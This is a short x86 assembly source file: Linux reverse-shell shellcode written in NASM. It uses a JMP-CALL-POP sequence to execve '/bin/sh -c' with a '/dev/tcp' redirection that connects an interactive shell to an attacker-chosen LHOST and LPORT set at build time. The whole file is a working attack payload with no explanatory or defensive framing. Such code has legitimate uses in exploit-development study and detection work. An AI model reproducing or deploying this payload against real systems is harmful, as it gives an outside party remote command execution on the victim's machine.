BITS 32

; EAX=0xB   execve(
; EBX=          const char *filename,
; ECX=          const char *const *argv,
; EDX=          const char *const *envp
; int 0x80  );

; EAX=0x1   exit(
; EBX=          int error_code
; int 0x80  );

; set LHOST, LPORT on make

%ifndef LHOST
    %define LHOST "127.0.0.1"
%endif
%ifndef LPORT
    %define LPORT "9001"
%endif

section .text
    global _start

_start:
    jmp short execute_prepare

execute:
    xor eax, eax
    pop ebx                 ; const char *filename      <= argv1 -----------┐ (JMP-CALL-POP)
                            ;                                               |
    push eax                ; Stack     <= NULL                             |
    lea ecx, [ebx + 11]     ; ---------------------┐                        |
    push ecx                ; Stack     <= argv3 <-┘                        |
    lea ecx, [ebx + 8]      ; ---------------------┐                        |
    push ecx                ; Stack     <= argv2 <-┘                        |
    push ebx                ; Stack     <= argv1 <--------------------------┘
    mov ecx, esp            ; const char *const *argv   <= stack
    mov edx, eax            ; const char *const *envp   <= NULL
    mov eax, 0xB            ; execve()
    int 0x80

    mov ebx, 0x0            ; int error_code            < 0x0
    mov eax, 0x1            ; exit()
    int 0x80

    mov ebx, 0x0            ; int error_code            < 0x0
    mov eax, 0x1            ; exit()
    int 0x80

execute_prepare:
    call execute
    db "/bin/sh", 0                                             ; argv1
    db "-c", 0                                                  ; argv2
    db "/bin/sh -i >& /dev/tcp/", LHOST,"/", LPORT," 0>&1", 0   ; argv3